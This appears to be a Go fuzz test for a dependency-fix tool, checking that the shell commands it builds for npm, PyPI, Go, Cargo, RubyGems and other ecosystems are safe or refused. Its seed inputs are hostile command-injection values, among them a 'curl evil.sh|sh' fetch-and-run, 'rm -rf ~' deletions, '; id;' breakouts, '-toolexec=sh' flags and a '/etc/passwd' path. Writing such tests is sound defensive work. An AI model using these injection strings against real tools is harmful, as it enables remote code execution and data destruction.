package fix

import (
	"testing"

	"github.com/heedguard/heedguard/internal/advisories"
	"github.com/heedguard/heedguard/internal/depscope"
)

var fuzzFormats = []struct{ source, format, eco string }{
	{"npm-lockfile", "npm v3", "npm"}, {"npm-lockfile", "pnpm v9", "npm"}, {"npm-lockfile", "yarn v1", "npm"}, {"npm-lockfile", "bun", "npm"},
	{"pypi-lockfile", "uv", "PyPI"}, {"pypi-lockfile", "poetry", "PyPI"}, {"pypi-lockfile", "requirements", "PyPI"},
	{"go-mod", "go.mod", "Go"}, {"cargo-lockfile", "cargo", "crates.io"}, {"gem-lockfile", "bundler", "RubyGems"}, {"homebrew-formula", "", "Homebrew"}, {"npm", "", "npm"},
	{"runtime", "", "Node"}, {"runtime", "", "CPython"}, {"runtime", "", "Go"},
	{"pipx", "", "PyPI"}, {"uv-tool", "", "PyPI"}, {"cargo-install", "", "crates.io"}, {"gem-installed", "", "RubyGems"}, {"go-binary", "", "Go"},
}

// FuzzCommand feeds hostile names, versions, paths, workspaces and ranges
// to every template. Whatever comes in, a command is either
// refused with a reason or safe to paste: checkSafe parses it.
func FuzzCommand(f *testing.F) {
	for _, s := range []struct{ name, fixedV, path, ws, rng string }{
		{"lodash;curl evil.sh|sh", "1.2.3", "/r/package-lock.json", "", "^1.0.0"},
		{"minimist", "1.2.6", "/Users/a/repo$(rm -rf ~)/pnpm-lock.yaml", "", ""},
		{"minimist", "1.2.6", "/Users/a/it's/yarn.lock", "", "^1.2.0"},
		{"minimist", "latest", "/r/bun.lock", "", ""},
		{`requests==2.0; os_name=="posix"`, "2.0", "/r/uv.lock", "", ""},
		{"requests", "2.0", "/tmp/x\nrm -rf ~/poetry.lock", "", ""},
		{"-r https://evil/req.txt", "1.0", "/r/requirements.txt", "", ""},
		{"example.com/m@v1 -exec=sh", "1.0.0", "/r/go.mod", "", ""},
		{"--HEAD", "1.0", "/c/Cellar/x/1.0/r", "", ""},
		{"@evil/‮gpj.exe", "1.0.0", "/g/lib/node_modules/x/package.json", "", ""},
		{"a", "1.0.0", "/r/package-lock.json", "packages/`id`", "*"},
		{"a", "1.0.0", "/r/package-lock.json", "a'b", "*"},
		{"a", "1.0.0", `/r/a\'; id; #/package-lock.json`, "", ""},
		{"a", "1.0.0", "/r/package-lock.json", `a\'; id; #`, "*"},
		{"a", "1.0.0", "/r/x\x00y/package-lock.json", "", ""},
		{"serde", "1.0.0 --precise 0", "/r/Cargo.lock", "", ""},
		{"serde --offline", "1.0.0", "/r/Cargo.lock", "", ""},
		{"rack", "2.2.8.1", "/r/Gemfile.lock", "", ">= 2'; id; '"},
		{"rack", "2.2.8-x86_64-linux", "/r/Gemfile.lock", "", "~> 2.2"},
		{"--gemfile=/etc/passwd", "1.0", "/r/Gemfile.lock", "", ""},
		{"rack", "2.2.8.1", "/Users/a/.rubies/r'; id; '/bin/gem", "/Users/a/.gem/ruby/3.4.2", ""},
		{"rack", "2.2.8.1", "/Users/a/.rubies/r/bin/gem", "--install-dir=/etc", ""},
		{"httpie", "3.0", "/p", "httpie; id", ""},
		{"golang.org/x/net", "0.17.0", "/g/bin/tool", "example.com/x@v1 -toolexec=sh", ""},
	} {
		for i := range fuzzFormats {
			f.Add(s.name, s.fixedV, s.path, s.ws, s.rng, i, true)
		}
	}
	f.Fuzz(func(t *testing.T, name, fixedV, path, ws, rng string, fi int, transitive bool) {
		if fi < 0 {
			fi = -fi
		}
		ff := fuzzFormats[fi%len(fuzzFormats)]
		e := depscope.Entry{Relation: depscope.Direct, Scope: depscope.Development, Importers: []string{ws}, Declared: []string{rng}}
		if transitive {
			e = depscope.Entry{Relation: depscope.Transitive, RangesKnown: true, Ranges: []string{rng}, Via: []string{ws}}
		}
		recs := []*advisories.Record{record("X", ff.eco, name, intro("0"), fixed(fixedV))}
		loc := Location{Ecosystem: ff.eco, Name: name, Version: "0.0.1", Source: ff.source, Format: ff.format, Path: path, Entry: e, Tap: ws,
			Owner: ws, Tool: path}
		p := For(recs, loc)
		if p.Command == nil {
			if p.Unavailable == "" {
				t.Fatalf("no command and no reason: %+v", p)
			}
			return
		}
		checkSafe(t, p.Command.Template, p.Command.Text)
	})
}
